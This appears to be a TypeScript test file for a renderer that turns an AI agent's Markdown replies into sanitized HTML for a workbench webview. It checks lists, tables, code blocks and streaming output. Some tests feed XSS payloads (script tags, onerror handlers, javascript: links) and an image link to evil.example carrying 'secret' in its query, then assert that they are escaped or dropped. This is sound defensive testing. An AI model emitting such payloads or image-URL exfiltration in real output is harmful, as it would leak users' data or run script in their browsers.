import assert from "node:assert/strict";
import test from "node:test";
import { renderAgentMarkdown } from "./agentMarkdown.ts";

test("renders model Markdown into structured HTML", () => {
  const html = renderAgentMarkdown(
    [
      "## 结论",
      "",
      "第一行",
      "第二行",
      "",
      "- **#n-201** 已证伪",
      "- 下游 `#d-401` 待复核",
      "",
      "1. 先复核",
      "2. 再沉淀",
      "",
      "```ts",
      "const a = 1 < 2;",
      "```",
      "",
      "| 节点 | 状态 |",
      "| --- | --- |",
      "| n-201 | falsified |",
    ].join("\n"),
  );
  assert.match(html, /<h2>结论<\/h2>/);
  assert.match(html, /<p>第一行<br>第二行<\/p>/, "single newlines become line breaks");
  assert.match(html, /<ul>\s*<li><strong>#n-201<\/strong> 已证伪<\/li>/);
  assert.match(html, /<ol>\s*<li>先复核<\/li>/);
  assert.match(html, /<pre><code class="language-ts">const a = 1 &lt; 2;\n<\/code><\/pre>/);
  assert.match(html, /<table>/);
  assert.match(html, /<td>falsified<\/td>/);
});

test("keeps the code and strong shapes that linkifyAgentRefs turns into reference chips", () => {
  const html = renderAgentMarkdown("见 `#d-401`、`@2026-06-29`、`what-if/escrow` 与 `cases/w.md`，涉及 **@W女士**。");
  assert.ok(html.includes("<code>#d-401</code>"));
  assert.ok(html.includes("<code>@2026-06-29</code>"));
  assert.ok(html.includes("<code>what-if/escrow</code>"));
  assert.ok(html.includes("<code>cases/w.md</code>"));
  assert.ok(html.includes("<strong>@W女士</strong>"));
});

test("passes the embedded planner's attribute-free HTML through unchanged", () => {
  const planner =
    "<p>证伪不会删除节点：保留 <code>invalidated_at</code>。</p><p><b>证伪源</b></p><ul><li><code>#n-201</code> 渠道失效</li></ul>";
  assert.equal(renderAgentMarkdown(planner), planner);
});

test("escapes raw HTML outside the bare-tag allowlist", () => {
  const html = renderAgentMarkdown(
    [
      '<script>alert(1)</script>',
      "",
      'hi <img src=x onerror="alert(1)"> there <a href="javascript:alert(1)">x</a>',
      "",
      '<p class="x" onclick="alert(1)">attr</p>',
      "",
      "<<b>nested</b>",
    ].join("\n"),
  );
  assert.ok(!/<script/i.test(html), html);
  assert.ok(!/<img/i.test(html), html);
  assert.ok(!/<a\b/i.test(html), html);
  assert.ok(!/<p class/i.test(html), html);
  assert.ok(html.includes("&lt;script&gt;"), html);
  assert.ok(html.includes("&lt;<b>nested</b>"), html);
});

test("never emits images or navigating links", () => {
  const html = renderAgentMarkdown(
    "![leak](https://evil.example/?q=secret) [docs](https://example.com/a?b=1) [bad](javascript:alert(1)) <https://auto.example>",
  );
  assert.ok(!/<img/i.test(html), "images could exfiltrate data through their URL");
  assert.ok(!/href=/i.test(html), "a link would navigate the workbench webview away");
  assert.ok(html.includes("leak"), "alt text stays readable");
  assert.ok(html.includes('<span class="ap-link" title="https://example.com/a?b=1">docs</span>'), html);
  assert.ok(html.includes("bad") && !html.includes("javascript:"), html);
  assert.ok(html.includes('<span class="ap-link" title="https://auto.example">https://auto.example</span>'), html);
});

test("renders an unfinished streaming reply without throwing", () => {
  const html = renderAgentMarkdown("正在分析：\n\n```\nconst partial = ");
  assert.match(html, /<pre><code>const partial = /);
  assert.equal(renderAgentMarkdown(""), "");
});

test("renders keystave-mode fenced YAML blocks into interactive Mode Draft cards and escapes XSS", () => {
  const html = renderAgentMarkdown(
    [
      "下面是定制的场景草案：",
      "",
      "```keystave-mode",
      "schema: 1",
      "id: clinical_ops",
      "name: { zh: <script>alert(1)</script> 临床, en: Clinical }",
      "kinds:",
      "  病征: { class: evidence }",
      "```",
    ].join("\n"),
  );
  assert.ok(html.includes('data-mode-draft-card="true"'), html);
  assert.ok(html.includes('data-mode-yaml="true"'), html);
  assert.ok(html.includes('data-mode-draft-preview="true"'), html);
  assert.ok(html.includes('data-mode-draft-action="save-library"'), html);
  assert.ok(html.includes('data-mode-draft-action="apply-project"'), html);
  assert.ok(!/<script/i.test(html), "must escape script tags inside keystave-mode YAML");
  assert.ok(html.includes("&lt;script&gt;alert(1)&lt;/script&gt;"), html);
});
